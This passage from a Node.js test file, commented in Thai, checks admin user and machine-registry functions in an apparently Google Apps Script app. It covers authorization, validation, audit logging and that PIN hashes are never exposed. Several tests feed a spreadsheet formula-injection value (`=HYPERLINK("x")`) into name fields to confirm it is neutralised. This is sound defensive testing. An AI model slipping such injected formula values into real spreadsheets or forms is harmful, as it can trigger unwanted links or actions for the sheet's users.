  const code = fs.readFileSync("gas/Code.gs", "utf8"), app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8");
  ["apiAdminGetUsers(token)", "apiAdminSaveUser(token, p)"].forEach((sig) =>
    assert.ok(new RegExp("function " + sig.replace(/[()]/g, "\\$&") + " \\{\\s*(var admin = )?requireAuth_\\(token, 'ADMIN'\\)").test(code), sig + " ต้องเริ่มด้วย requireAuth_(token, 'ADMIN')"));

  const HEAD = ["อีเมล", "ชื่อ-นามสกุล", "บทบาท", "ใช้งาน", "PIN", "SALT", "FAILED", "LOCKED", "รูป", "ชื่อเดิมที่เคยใช้", "สถานีประจำ", "สิทธิ์เสริม"];
  const future = new Date(Date.now() + 36e5);
  const base = () => [
    ["admin@x.com", "แอดมิน", "ADMIN", "ใช่", "HASH-A", "SALT-A", 0, "", "", "", "", ""],
    ["boss@x.com", "หัวหน้าบอส", "ADMIN", "ใช่", "HASH-B", "SALT-B", 0, "", "", "", "", ""],
    ["lek@x.com", "ช่างเล็ก", "TECH", true, "HASH-L", "SALT-L", 3, future, "", "เล็ก", "EXT", "RD,FOO"],
    ["new@x.com", "คนใหม่", "TECH", "ใช่", "", "", 0, "", "", "", "", ""]
  ];
  const mk = () => {
    const g = {}; vm.runInNewContext(code, g);
    const data = [HEAD.slice(), ...base()], audits = [];
    const sh = { data, getLastRow: () => data.length, getLastColumn: () => HEAD.length,
      getDataRange: () => ({ getValues: () => data.map((r) => r.slice()) }),
      getRange: (r, c, nr, nc) => ({
        setValue(v) { data[r - 1][c - 1] = v; return this; },
        setValues(vs) { vs.forEach((row, i) => { data[r - 1 + i] = data[r - 1 + i] || []; row.forEach((v, j) => { data[r - 1 + i][c - 1 + j] = v; }); }); return this; }
      }) };
    g.sheet_ = () => sh;
    g.requireAuth_ = (tk, min) => { if (tk === "tv") throw new Error("บัญชี TV ดูข้อมูลได้อย่างเดียว"); if (tk === "lead") throw new Error("บัญชีนี้ไม่มีสิทธิ์ทำรายการนี้");
      return tk === "owner" ? { email: "owner@x.com", name: "เจ้าของ", role: "ADMIN" } : { email: "admin@x.com", name: "แอดมิน", role: "ADMIN" }; };
    g.writeAudit_ = (a, tkt, d, who) => audits.push({ a, d: JSON.parse(JSON.stringify(d)), who });
    g.clearCache = () => { g.cleared = (g.cleared || 0) + 1; };
    g.stations_ = () => ["EXT", "UV"];
    g.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) };
    return { g, sh, data, audits };
  };
  const J = (o) => JSON.parse(JSON.stringify(o));
  const P = (extra) => Object.assign({ mode: "edit", email: "lek@x.com", name: "ช่างเล็ก", role: "TECH", active: true, station: "EXT", perms: "RD" }, extra);

  // สิทธิ์
  let m = mk();
  ["tv", "lead"].forEach((tk) => { assert.throws(() => m.g.apiAdminGetUsers(tk), /ไม่มีสิทธิ์|ดูข้อมูลได้อย่างเดียว/); assert.throws(() => m.g.apiAdminSaveUser(tk, P()), /ไม่มีสิทธิ์|ดูข้อมูลได้อย่างเดียว/); });

  // อ่าน: ไม่มี PIN/SALT ออกมา · บอกแค่ตั้งแล้วหรือยัง · ล็อกอยู่
  const got = J(m.g.apiAdminGetUsers("admin"));
  const blob = JSON.stringify(got);
  assert.ok(!/HASH-|SALT-/.test(blob), "ห้ามมีแฮช PIN/SALT ในผลที่ส่งออก");
  const lek = got.users.find((u) => u.email === "lek@x.com");
  assert.deepStrictEqual([lek.hasPin, lek.locked, lek.active, lek.station, lek.perms, lek.aliases], [true, true, true, "EXT", "RD,FOO", "เล็ก"]);
  assert.strictEqual(got.users.find((u) => u.email === "new@x.com").hasPin, false);
  assert.strictEqual(got.me, "admin@x.com");
  assert.deepStrictEqual([got.roles.join(), got.perms], ["TECH,MT,LEAD,ENG,ADMIN,GM,DGM,DM,TV", ["RD", "RDVIEW", "DCC"]]);

  // ตรวจค่า: ผิดข้อเดียว ไม่เขียน
  const snap = JSON.stringify(m.data);
  [
    [P({ mode: "x" }), /คำสั่งไม่ถูกต้อง/], [P({ email: "ไม่ใช่อีเมล" }), /อีเมลไม่ถูกต้อง/], [P({ name: "  " }), /ต้องใส่ชื่อ/], [P({ name: "ก".repeat(81) }), /เกิน 80/],
    [P({ role: "SUPER" }), /บทบาทไม่ถูกต้อง/], [P({ active: "ใช่" }), /สถานะใช้งาน/], [P({ perms: "ALL" }), /สิทธิ์เสริมไม่ถูกต้อง/],
    [P({ station: "ไม่มีสถานีนี้" }), /ไม่มีในทะเบียนเครื่องจักร/], [P({ name: "คนใหม่" }), /ชื่อ "คนใหม่" อยู่แล้ว/], [P({ name: "คนใหม่ " }), /อยู่แล้ว/],
    [P({ email: "ghost@x.com" }), /ไม่พบผู้ใช้/], [P({ mode: "add", email: "LEK@x.com", name: "ชื่อใหม่เอี่ยม" }), /มีอีเมลนี้อยู่แล้ว/]
  ].forEach(([p, re]) => assert.throws(() => m.g.apiAdminSaveUser("admin", p), re, JSON.stringify(p)));
  assert.strictEqual(JSON.stringify(m.data), snap, "คำขอที่ผิดต้องไม่เขียนอะไร");

  // กันล็อกตัวเอง
  assert.throws(() => m.g.apiAdminSaveUser("admin", P({ email: "admin@x.com", name: "แอดมิน", role: "LEAD", station: "", perms: "" })), /ของตัวเองไม่ได้/);
  assert.throws(() => m.g.apiAdminSaveUser("admin", P({ email: "ADMIN@x.com", name: "แอดมิน", role: "ADMIN", active: false, station: "", perms: "" })), /ของตัวเองไม่ได้/);
  // เหลือผู้ดูแลที่ใช้งานอยู่ ≥ 1: เจ้าของ (ไม่อยู่ในชีต) ลดบอสซึ่งเป็น ADMIN คนเดียวไม่ได้... แต่ลดจากสองคนเหลือคนเดียวได้
  m.data[1][2] = "LEAD";                                    // admin@ ลดเป็น LEAD ในชีต → ADMIN ใช้งานอยู่เหลือ boss คนเดียว
  assert.throws(() => m.g.apiAdminSaveUser("owner", P({ email: "boss@x.com", name: "หัวหน้าบอส", role: "TECH", station: "", perms: "" })), /ผู้ดูแลระบบที่ใช้งานอยู่อย่างน้อย 1 คน/);
  assert.throws(() => m.g.apiAdminSaveUser("owner", P({ email: "boss@x.com", name: "หัวหน้าบอส", role: "ADMIN", active: false, station: "", perms: "" })), /อย่างน้อย 1 คน/);
  m.data[1][2] = "ADMIN";
  // ผู้จัดการโรงงาน/รอง/แผนก: ตั้งผ่านหน้านี้ได้ · นับเป็นผู้ดูแลที่เหลือ (ระดับ 3) · ผู้จัดการเปลี่ยนบทบาทตัวเองข้ามระดับ 3 ด้วยกันได้ แต่ลดตัวเองลงไม่ได้
  for (const r of ["GM", "DGM", "DM"]) {
    m = mk();
    m.g.apiAdminSaveUser("admin", P({ role: r, station: "", perms: "" }));
    assert.strictEqual(m.data[3][2], r, r + " ถูกเขียนลงชีต Users");
  }
  m = mk();
  m.data[1][2] = "LEAD"; m.data[3][2] = "GM";               // ADMIN ใช้งานอยู่เหลือ boss คนเดียว แต่ lek เป็น GM (ระดับ 3) → ลด boss เป็น TECH ต้องทำได้
  m.g.apiAdminSaveUser("owner", P({ email: "boss@x.com", name: "หัวหน้าบอส", role: "TECH", station: "", perms: "" }));
  assert.strictEqual(m.data.find((r) => r[0] === "boss@x.com")[2], "TECH", "มี GM ใช้งานอยู่ = ยังมีผู้อนุมัติเหลือ ลดแอดมินคนสุดท้ายได้");
  m = mk();
  const own = (role, extra) => m.g.apiAdminSaveUser("admin", P(Object.assign({ email: "admin@x.com", name: "แอดมิน", role, station: "", perms: "" }, extra || {})));
  assert.throws(() => own("DM", { active: false }), /ของตัวเองไม่ได้/, "ปิดบัญชีตัวเองไม่ได้ แม้เป็นบทบาทผู้บริหาร");
  assert.throws(() => own("TECH"), /ของตัวเองไม่ได้/, "ลดตัวเองต่ำกว่าระดับ 3 ไม่ได้");
  own("GM");
  assert.strictEqual(m.data[1][2], "GM", "ย้ายตัวเองไปบทบาทระดับ 3 อื่นได้");
  m = mk();                                                  // ส่วนถัดไปเริ่มจากชีตสะอาด
  // ผู้จัดการแผนก: สถานีประจำใส่หลายสถานีได้ (ตรวจทุกตัวกับทะเบียน) · บทบาทอื่นยังได้สถานีเดียว
  m.g.apiAdminSaveUser("admin", P({ role: "DM", station: " EXT ,UV;; ", perms: "" }));
  assert.strictEqual(m.data[3][10], "EXT, UV", "เก็บเป็น EXT, UV เรียบร้อย");
  assert.throws(() => m.g.apiAdminSaveUser("admin", P({ role: "DM", station: "EXT, XX", perms: "" })), /สถานี "XX" ไม่มีในทะเบียน/);
  assert.throws(() => m.g.apiAdminSaveUser("admin", P({ role: "LEAD", station: "EXT, UV", perms: "" })), /ไม่มีในทะเบียน/, "บทบาทอื่นไม่ใช่หลายสถานี");
  m.g.apiAdminSaveUser("admin", P({ role: "DM", station: "", perms: "" }));
  assert.strictEqual(m.data[3][10], "", "DM เว้นว่าง = ทั้งโรงงาน");
  m = mk();

  // แก้: บทบาท/สถานี/สิทธิ์ (คง FOO) · ปิดบัญชีที่เป็นกล่องติ๊ก → ยังเป็น boolean · ไม่แตะ PIN/SALT/FAILED/LOCKED
  const pinCols = () => JSON.stringify(m.data.map((r) => [r[4], r[5], r[6], r[7]]));
  const pins0 = pinCols();
  let r = J(m.g.apiAdminSaveUser("admin", P({ role: "LEAD", station: "UV", perms: "RDVIEW", active: false })));
  assert.deepStrictEqual([m.data[3][2], m.data[3][3], m.data[3][10], m.data[3][11]], ["LEAD", false, "UV", "FOO,RDVIEW"]);
  assert.strictEqual(typeof m.data[3][3], "boolean", "ช่องที่เป็นกล่องติ๊กต้องยังเป็นกล่องติ๊ก");
  assert.strictEqual(pinCols(), pins0, "PIN/SALT/FAILED/LOCKED ต้องไม่ถูกแตะเลย");
  assert.strictEqual(r.saved, 4);
  assert.strictEqual(m.audits.length, 1);
  assert.strictEqual(m.audits[0].a, "แก้ผู้ใช้");
  assert.strictEqual(m.audits[0].who, "แอดมิน");
  assert.ok(m.audits[0].d.every((d) => d.field.startsWith("lek@x.com · ")) && !/HASH|SALT/.test(JSON.stringify(m.audits)));
  assert.strictEqual(m.g.cleared, 1);
  assert.strictEqual(r.users.find((u) => u.email === "lek@x.com").active, false, "ผลที่ส่งกลับเป็นค่าสด");
  // เปิดคืน + ลบสิทธิ์เสริม (คง FOO)
  m.g.apiAdminSaveUser("admin", P({ role: "LEAD", station: "UV", perms: "", active: true }));
  assert.deepStrictEqual([m.data[3][3], m.data[3][11]], [true, "FOO"]);
  // DCC: ตั้งได้ (คง FOO) · ช่องเลือกได้ค่าเดียว สลับเป็น RD แล้ว DCC หาย ไม่ค้างปนกัน · กลับเป็นไม่มี
  m.g.apiAdminSaveUser("admin", P({ role: "LEAD", station: "UV", perms: "dcc", active: true }));
  assert.strictEqual(m.data[3][11], "FOO,DCC");
  m.g.apiAdminSaveUser("admin", P({ role: "LEAD", station: "UV", perms: "RD", active: true }));
  assert.strictEqual(m.data[3][11], "FOO,RD", "DCC กับ RD ไม่อยู่ด้วยกันเมื่อตั้งผ่านหน้านี้");
  m.g.apiAdminSaveUser("admin", P({ role: "LEAD", station: "UV", perms: "", active: true }));
  assert.strictEqual(m.data[3][11], "FOO");
  assert.throws(() => m.g.apiAdminSaveUser("admin", P({ role: "LEAD", station: "UV", perms: "DCCX", active: true })), /สิทธิ์เสริมไม่ถูกต้อง/, "ค่าที่ไม่รู้จักยังถูกปฏิเสธ");
  // ไม่เปลี่ยน = ไม่เขียน ไม่ล้างแคช ไม่ลง Audit
  const n0 = m.audits.length, c0 = m.g.cleared;
  assert.strictEqual(J(m.g.apiAdminSaveUser("admin", P({ role: "LEAD", station: "UV", perms: "", active: true }))).saved, 0);
  assert.deepStrictEqual([m.audits.length, m.g.cleared], [n0, c0]);

  // เปลี่ยนชื่อ → ชื่อเดิมเข้า alias (ไม่ซ้ำ)
  m.g.apiAdminSaveUser("admin", P({ name: "  ช่างเล็ก   ใหญ่ ", role: "LEAD", station: "UV", perms: "" }));
  assert.strictEqual(m.data[3][1], "ช่างเล็ก ใหญ่", "ชื่อถูกจัดช่องว่าง");
  assert.strictEqual(m.data[3][9], "เล็ก, ช่างเล็ก", "ชื่อเดิมต่อท้ายชื่อเดิมที่เคยใช้");
  m.g.apiAdminSaveUser("admin", P({ name: "ช่างเล็ก", role: "LEAD", station: "UV", perms: "" }));
  assert.strictEqual(m.data[3][9], "เล็ก, ช่างเล็ก, ช่างเล็ก ใหญ่", "เปลี่ยนไปมา alias ต้องไม่ซ้ำและไม่ตกหล่น");

  // เพิ่มผู้ใช้: แถวใหม่ตามหัวคอลัมน์ · PIN/SALT ว่าง · ชื่อกันสูตร · อีเมลเป็นตัวพิมพ์เล็ก
  const len0 = m.data.length;
  r = J(m.g.apiAdminSaveUser("admin", { mode: "add", email: " Tong@X.com ", name: "=HYPERLINK(\"x\")", role: "mt", active: true, station: "UV", perms: "RDVIEW" }));
  const nr = m.data[len0];
  assert.strictEqual(m.data.length, len0 + 1);
  assert.deepStrictEqual([nr[0], nr[2], nr[3], nr[4], nr[5], nr[6], nr[10], nr[11]], ["tong@x.com", "MT", "ใช่", "", "", 0, "UV", "RDVIEW"]);
  assert.strictEqual(nr[1][0], "'", "ชื่อที่ขึ้นต้นด้วย = ถูกกันไม่ให้เป็นสูตร");
  assert.strictEqual(nr.length, HEAD.length);
  assert.strictEqual(m.audits[m.audits.length - 1].a, "เพิ่มผู้ใช้");
  assert.strictEqual(r.users.find((u) => u.email === "tong@x.com").hasPin, false);

  // อีเมลซ้ำในชีต: ไม่ยอมแก้ (login/สิทธิ์ใช้คนละแถว เสี่ยงผิดคน)
  m.data.push(["lek@x.com", "ซ้ำ", "TECH", "ใช่", "", "", 0, "", "", "", "", ""]);
  assert.throws(() => m.g.apiAdminSaveUser("admin", P({ role: "LEAD" })), /ซ้ำในชีต Users/);
  assert.ok(J(m.g.apiAdminGetUsers("admin")).users.filter((u) => u.email === "lek@x.com").every((u) => u.dup), "แสดงป้ายซ้ำให้เห็น");

  // ชีตขาดคอลัมน์ที่ต้องใช้ → บอกให้รัน upgradeSheet ไม่เขียนผิดช่อง
  m = mk(); m.data[0][11] = "";
  assert.throws(() => m.g.apiAdminGetUsers("admin"), /ไม่มีคอลัมน์ "สิทธิ์เสริม"/);

  // ไม่มีเส้นทางตั้ง/รีเซ็ต PIN ผ่านเว็บ
  const srv = code.slice(code.indexOf("function usersTable_()"), code.indexOf("function notifyNewTicket_(t)"));
  assert.ok(!/hashPin_|randomHex_|resetPin|\['PIN'\]\s*\]\s*=|setValue\([^)]*PIN/.test(srv.replace(/\/\*[\s\S]*?\*\//g, "")), "ส่วนผู้ใช้ต้องไม่ตั้ง/รีเซ็ต PIN");

  // หน้าเว็บ
  assert.ok(/id="admSubs"/.test(idx) && /data-admsub="users"/.test(idx));
  const js = app.slice(app.indexOf("const ADM = "), app.indexOf("async function rdAccess()"));
  assert.ok(/apiAdminGetUsers/.test(js) && /gsAuth\("apiAdminSaveUser", p\)/.test(js));
  assert.ok(!/type="password"|admUPin|name="pin"/i.test(js), "หน้านี้ไม่มีช่อง PIN");
  assert.ok(/disabled" : ""/.test(js) && /const self = !!u && u\.email === U\.me;/.test(js), "บัญชีตัวเองห้ามแก้บทบาท/ปิดบัญชี (server ตรวจซ้ำ)");
  assert.ok(!/(^|[^:"'`])\/\/[^\n]*/.test(js.replace(/\/\*[\s\S]*?\*\//g, "").replace(/`[^`]*`/g, "").replace(/"[^"\n]*"/g, "")), "ไม่มีสแลชคู่ที่ HtmlService จะตัดทิ้ง");
}

/* ═══ ทะเบียนเครื่องจักร (แอดมินเท่านั้น): เพิ่ม/แก้/ปิดใช้งาน · ไม่ลบแถว · ชื่อ/รหัส/ชื่อเดิมไม่ชนกัน · ชื่อเก่าเป็น alias ═══ */
{
  const code = fs.readFileSync("gas/Code.gs", "utf8"), app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8");
  ["apiAdminGetMachines(token)", "apiAdminSaveMachine(token, p)"].forEach((sig) =>
    assert.ok(new RegExp("function " + sig.replace(/[()]/g, "\\$&") + " \\{\\s*(var admin = )?requireAuth_\\(token, 'ADMIN'\\)").test(code), sig + " ต้องเริ่มด้วย requireAuth_(token, 'ADMIN')"));

  const HEAD = ["รหัสเครื่อง", "ชื่อเครื่องจักร", "ประเภท", "อาคาร", "ยี่ห้อ/รุ่น", "ผู้ให้บริการ", "ผู้ดูแล", "ชื่อเดิมที่เคยใช้", "ใช้งาน"];
  const base = () => [
    ["SM-B4-EX-01", "Extrusion 1 - 80", "เครื่องจักรหลัก", "อาคาร B4", "SWDB-1", "Sky win", "ช่าง Ext", "Ext1-80, Ext 1", "ใช่"],
    ["SM-B3-UV-01", "UV 1", "เครื่องจักรหลัก", "อาคาร B3", "", "", "ช่าง UV", "UV1", true],
    ["", "Air pump", "อุปกรณ์สนับสนุน", "", "", "", "", "", "ใช่"],
    ["SM-OLD-01", "เครื่องเก่า", "เครื่องจักรรอง", "", "", "", "", "", "ไม่"]
  ];
  const mk = () => {
    const g = {}; vm.runInNewContext(code, g);
    const data = [HEAD.slice(), ...base()], audits = [];
    const sh = { data, getLastRow: () => data.length, getLastColumn: () => data[0].length,
      getDataRange: () => ({ getValues: () => data.map((r) => r.slice()) }),
      getRange: (r, c, h, w) => ({
        getValues() { return [data[r - 1].slice(c - 1, c - 1 + (w || 1))]; },
        setValue(v) { data[r - 1][c - 1] = v; return this; },
        setValues(vs) { vs.forEach((row, i) => { data[r - 1 + i] = data[r - 1 + i] || []; row.forEach((v, j) => { data[r - 1 + i][c - 1 + j] = v; }); }); return this; }
      }) };
    g.sheet_ = () => sh;
    g.requireAuth_ = (tk) => { if (tk === "tv") throw new Error("บัญชี TV ดูข้อมูลได้อย่างเดียว"); if (tk === "lead") throw new Error("บัญชีนี้ไม่มีสิทธิ์ทำรายการนี้"); return { email: "admin@x.com", name: "แอดมิน", role: "ADMIN" }; };
    g.writeAudit_ = (a, tkt, d, who) => audits.push({ a, d: JSON.parse(JSON.stringify(d)), who });
    g.clearCache = () => { g.cleared = (g.cleared || 0) + 1; };
    g.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) };
    g.SpreadsheetApp = { flush() {} };
    return { g, sh, data, audits };
  };
  const J = (o) => JSON.parse(JSON.stringify(o));
  const E = (extra) => Object.assign({ mode: "edit", orig: "UV 1", code: "SM-B3-UV-01", name: "UV 1", group: "เครื่องจักรหลัก", location: "อาคาร B3", detail: "", provider: "", owner: "ช่าง UV", aliases: "UV1", active: true }, extra);
  const A = (extra) => Object.assign({ mode: "add", orig: "", code: "SM-B2-XP-02", name: "XPE 2", group: "เครื่องจักรหลัก", location: "อาคาร B2", detail: "Haofu", provider: "Haofu", owner: "ช่าง XPE", aliases: "", active: true }, extra);

  let m = mk();
  ["tv", "lead"].forEach((tk) => { assert.throws(() => m.g.apiAdminGetMachines(tk), /ไม่มีสิทธิ์|ดูข้อมูลได้อย่างเดียว/); assert.throws(() => m.g.apiAdminSaveMachine(tk, A()), /ไม่มีสิทธิ์|ดูข้อมูลได้อย่างเดียว/); });

  // อ่าน: เครื่องที่ปิดอยู่ก็เห็น · ประเภท = ฐาน + ที่มีในชีต · ผู้ดูแลไม่ซ้ำ · ไม่ส่งเลขแถวภายใน
  const got = J(m.g.apiAdminGetMachines("admin"));
  assert.strictEqual(got.machines.length, 4);
  assert.deepStrictEqual(got.groups, ["เครื่องจักรหลัก", "เครื่องจักรรอง", "อุปกรณ์สนับสนุน"]);
  assert.deepStrictEqual(got.owners, ["ช่าง Ext", "ช่าง UV"]);
  assert.strictEqual(got.machines[3].active, false);
  assert.ok(!("row" in got.machines[0]) && !("rawActive" in got.machines[0]));

  // ตรวจค่า: ผิดข้อเดียวไม่เขียน
  const snap = JSON.stringify(m.data);
  [
    [A({ mode: "x" }), /คำสั่งไม่ถูกต้อง/], [A({ name: " " }), /ต้องใส่ชื่อ/], [A({ name: "ก".repeat(81) }), /ยาวเกิน 80/], [A({ code: "ก-1" }), /รหัสเครื่องใช้ได้เฉพาะ/],
    [A({ group: "" }), /ต้องเลือกประเภท/], [A({ group: "ประเภทแปลก" }), /ไม่มีในทะเบียน/], [A({ active: "ใช่" }), /สถานะใช้งาน/],
    [A({ name: "uv 1" }), /ชื่อ "uv 1" ใช้กับเครื่อง "UV 1"/], [A({ name: "Ext1-80" }), /ใช้กับเครื่อง "Extrusion 1 - 80"/],        // ชื่อชนชื่อเดิมของเครื่องอื่น
    [A({ name: "sm-b3-uv-01" }), /ใช้กับเครื่อง/], [A({ code: "ext 1" }), /รหัส "ext 1" ใช้กับเครื่อง/], [A({ code: "SM-B3-UV-01" }), /รหัส/],
    [A({ aliases: "UV1" }), /ชื่อเดิม "UV1" ใช้กับเครื่อง "UV 1"/], [A({ aliases: "A, B, " + Array.from({ length: 20 }, (_, i) => "n" + i).join(",") }), /ไม่เกิน 20/],
    [E({ orig: "ไม่มีเครื่องนี้" }), /ไม่พบเครื่องจักร/], [E({ code: "SM-NEW" }), /รหัสเครื่องแก้ไม่ได้/], [E({ name: "Extrusion 1 - 80" }), /ใช้กับเครื่อง/],
    [E({ aliases: "Air pump" }), /ใช้กับเครื่อง "Air pump"/], [E({ aliases: "เครื่องเก่า" }), /ใช้กับเครื่อง "เครื่องเก่า"/]        // รวมเครื่องที่ปิดอยู่ด้วย
  ].forEach(([p, re]) => assert.throws(() => m.g.apiAdminSaveMachine("admin", p), re, JSON.stringify(p)));
  assert.strictEqual(JSON.stringify(m.data), snap, "คำขอที่ผิดต้องไม่เขียนอะไร");

  // เพิ่ม: แถวใหม่ตามหัวคอลัมน์ · กันสูตร · ล้างแคช · Audit
  const len0 = m.data.length;
  let r = J(m.g.apiAdminSaveMachine("admin", A({ name: "=HYPERLINK(\"x\")", aliases: "XPE2 , xpe2, XPE-2" })));
  const nr = m.data[len0];
  assert.strictEqual(m.data.length, len0 + 1);
  assert.deepStrictEqual([nr[0], nr[2], nr[3], nr[4], nr[5], nr[6], nr[8], nr.length], ["SM-B2-XP-02", "เครื่องจักรหลัก", "อาคาร B2", "Haofu", "Haofu", "ช่าง XPE", "ใช่", HEAD.length + 5]);   /* ชีตทะเบียนเดิมถูกเติมคอลัมน์ลิงก์ฟอร์มเช็คชีต/พารามิเตอร์ให้เองตอนเปิดหน้า → แถวใหม่กว้างขึ้น 2 ช่อง */
  assert.strictEqual(nr[1][0], "'", "ชื่อที่ขึ้นต้นด้วย = ถูกกันไม่ให้เป็นสูตร");
  {
    // ขอบเขตงาน: Utility / Facility / ว่าง (= เครื่องผลิต แยกหลัก/รองตามประเภท) · ค่าอื่นต้องถูกปฏิเสธ
    const m = mk(); m.g.apiAdminSaveMachine("admin", A({ code: "SM-B2-XP-05", name: "XPE 5" }));
    const iScope = m.data[0].indexOf("ขอบเขตงาน");
    assert.ok(iScope > -1, "ชีตทะเบียนต้องถูกเติมหัวคอลัมน์ ขอบเขตงาน เอง");
    assert.strictEqual(m.data[m.data.length - 1][iScope], "", "เครื่องที่ไม่ระบุขอบเขต = ว่าง");
    m.g.apiAdminSaveMachine("admin", A({ code: "SM-B4-CL-09", name: "Chiller X", group: "เครื่องจักรรอง", scope: " utility " }));
    assert.strictEqual(m.data[m.data.length - 1][iScope], "Utility", "ตัวพิมพ์/ช่องว่างถูกปรับให้ตรงรูปแบบ");
    assert.throws(() => m.g.apiAdminSaveMachine("admin", A({ code: "SM-Z-01", name: "Zed", scope: "Office" })), /ขอบเขตงาน/, "ค่านอกรายการต้องถูกปฏิเสธ");
    m.g.apiAdminSaveMachine("admin", E({ scope: "Facility" }));
    assert.strictEqual(m.data.find((x) => x[1] === "UV 1")[iScope], "Facility");
    assert.ok(m.audits[m.audits.length - 1].d.some((d) => /ขอบเขตงาน/.test(d.field) && d.newValue === "Facility"), "แก้ขอบเขตต้องลง Audit");
    m.g.readSheet_ = () => m.data.slice(1).map((r) => { const o = {}; m.data[0].forEach((h, i) => { o[h] = r[i]; }); return o; });
    m.g.machinesCache_ = null;
    const pubM = m.g.machines_(), pubMap = {}; pubM.forEach((x) => { pubMap[x.name] = x.scope; });
    assert.strictEqual(pubMap["Chiller X"], "Utility", "machines_() ต้องส่ง scope ให้หน้าเว็บกรองได้");
    assert.strictEqual(pubMap["UV 1"], "Facility");
    assert.strictEqual(pubMap["Extrusion 1 - 80"], "", "ไม่ระบุ = ว่าง ไม่ใช่ undefined");
    // นำเข้าหลายเครื่อง: คอลัมน์ที่ 11 = ขอบเขตงาน · ค่าแปลกทำให้แถวนั้นไม่ผ่าน
    const ri = J(m.g.apiAdminImportMachines("admin", [["", "Imp 1", "", "", "", "", "", "", "", "", "facility"], ["", "Imp 2", "", "", "", "", "", "", "", "", "Foo"]], { defaultGroup: "เครื่องจักรรอง", commit: false }));
    assert.deepStrictEqual(ri.results.map((x) => x.ok), [true, false]);
    assert.match(ri.results[1].msg, /ขอบเขตงาน/);
    m.g.apiAdminImportMachines("admin", [["", "Imp 1", "", "", "", "", "", "", "", "", "facility"]], { defaultGroup: "เครื่องจักรรอง", commit: true });
    assert.strictEqual(m.data[m.data.length - 1][iScope], "Facility");

    // ผู้รับผิดชอบเครื่อง (ชื่อคน) — คอลัมน์ใหม่ เติมหัวคอลัมน์เอง · ต่างจาก ผู้ดูแล (สถานีช่าง) · ไม่หลุดไปกับ machines_() ที่ผู้แจ้งซ่อมไม่ล็อกอินเห็น
    {
      const iResp = m.data[0].indexOf("ผู้รับผิดชอบเครื่อง");
      assert.ok(iResp > -1, "ชีตทะเบียนต้องถูกเติมหัวคอลัมน์ ผู้รับผิดชอบเครื่อง เอง");
      assert.strictEqual(m.data[m.data.length - 1][iResp], "", "ไม่ระบุ = ว่าง");
      m.g.apiAdminSaveMachine("admin", A({ code: "SM-B2-XP-06", name: "XPE 6", responsible: "  สมชาย   ใจดี " }));
      assert.strictEqual(m.data[m.data.length - 1][iResp], "สมชาย ใจดี", "ช่องว่างซ้อนถูกยุบ ตัดหัวท้าย");
      assert.strictEqual(m.data[m.data.length - 1][m.data[0].indexOf("ผู้ดูแล")], "ช่าง XPE", "ผู้ดูแล (สถานี) ไม่ถูกทับ");
      m.g.apiAdminSaveMachine("admin", A({ code: "SM-B2-XP-07", name: "XPE 7", responsible: "=HYPERLINK(\"x\")" }));
      assert.strictEqual(m.data[m.data.length - 1][iResp][0], "'", "ชื่อที่ขึ้นต้นด้วย = ถูกกันไม่ให้เป็นสูตร");
      assert.throws(() => m.g.apiAdminSaveMachine("admin", A({ code: "SM-Z-02", name: "Zed2", responsible: "ก".repeat(41) })), /ชื่อผู้รับผิดชอบ.*ยาวเกิน 40/, "ชื่อหนึ่งคนยาวเกิน 40");
      // หลายคนต่อเครื่อง (ไลน์ผลิตหนึ่งมีช่างหลายคน): คั่น , ; หรือบรรทัดใหม่ · ยุบชื่อซ้ำ (ไม่สนตัวพิมพ์) · เก็บเป็น "ชื่อ1, ชื่อ2"
      m.g.apiAdminSaveMachine("admin", A({ code: "SM-B2-XP-08", name: "XPE 8", responsible: " ช่างอทิป ,วิชัย;  ช่างอทิป\nPrasert , prasert ,, " }));
      assert.strictEqual(m.data[m.data.length - 1][iResp], "ช่างอทิป, วิชัย, Prasert", "คั่นได้ทั้ง , ; และขึ้นบรรทัดใหม่ · ซ้ำถูกยุบ · ช่องว่างหัวท้ายถูกตัด");
      m.g.apiAdminSaveMachine("admin", A({ code: "SM-B2-XP-09", name: "XPE 9", responsible: Array.from({ length: 12 }, (_, i) => "ช่าง" + i).join(",") }));
      assert.strictEqual(m.data[m.data.length - 1][iResp].split(", ").length, 12, "12 คนพอดีผ่าน");
      assert.throws(() => m.g.apiAdminSaveMachine("admin", A({ code: "SM-Z-03", name: "Zed3", responsible: Array.from({ length: 13 }, (_, i) => "ช่าง" + i).join(",") })), /ไม่เกิน 12 คน/, "13 คนถูกปฏิเสธ");
      m.g.apiAdminSaveMachine("admin", E({ orig: "UV 1", responsible: "วิชัย, สมศักดิ์" }));
      assert.strictEqual(m.data.find((x) => x[1] === "UV 1")[iResp], "วิชัย, สมศักดิ์", "แก้จากคนเดียวเป็นหลายคนได้");
      assert.strictEqual(J(m.g.apiAdminSaveMachine("admin", E({ orig: "UV 1", responsible: "วิชัย,สมศักดิ์ " }))).saved, 0, "ลำดับ/ชื่อเดิมเหมือนกัน (ต่างแค่รูปแบบการคั่น) = ไม่เปลี่ยน ไม่ลง Audit");
      m.g.apiAdminSaveMachine("admin", E({ orig: "UV 1", responsible: "" }));
      const nA = m.audits.length;
      m.g.apiAdminSaveMachine("admin", E({ responsible: "วิชัย" }));
      assert.strictEqual(m.data.find((x) => x[1] === "UV 1")[iResp], "วิชัย");
      assert.ok(m.audits[nA].d.some((d) => /ผู้รับผิดชอบเครื่อง/.test(d.field) && d.oldValue === "" && d.newValue === "วิชัย"), "แก้ผู้รับผิดชอบต้องลง Audit ค่าเดิม/ใหม่");
      const again = J(m.g.apiAdminSaveMachine("admin", E({ responsible: "วิชัย" })));
      assert.strictEqual(again.saved, 0, "ค่าเดิมไม่เปลี่ยน = ไม่เขียน ไม่ลง Audit");
      m.g.apiAdminSaveMachine("admin", E({ responsible: "" }));
      assert.strictEqual(m.data.find((x) => x[1] === "UV 1")[iResp], "", "ล้างชื่อได้");
      m.g.apiAdminSaveMachine("admin", E({ responsible: "วิชัย" }));
      m.g.readSheet_ = () => m.data.slice(1).map((r) => { const o = {}; m.data[0].forEach((h, i) => { o[h] = r[i]; }); return o; });
      m.g.machinesCache_ = null;
      assert.ok(m.g.machines_().every((x) => !("responsible" in x)), "machines_() (ส่งให้ผู้แจ้งซ่อมที่ไม่ล็อกอิน) ต้องไม่มีชื่อผู้รับผิดชอบ");
      const pay = J(m.g.apiAdminGetMachines("admin"));
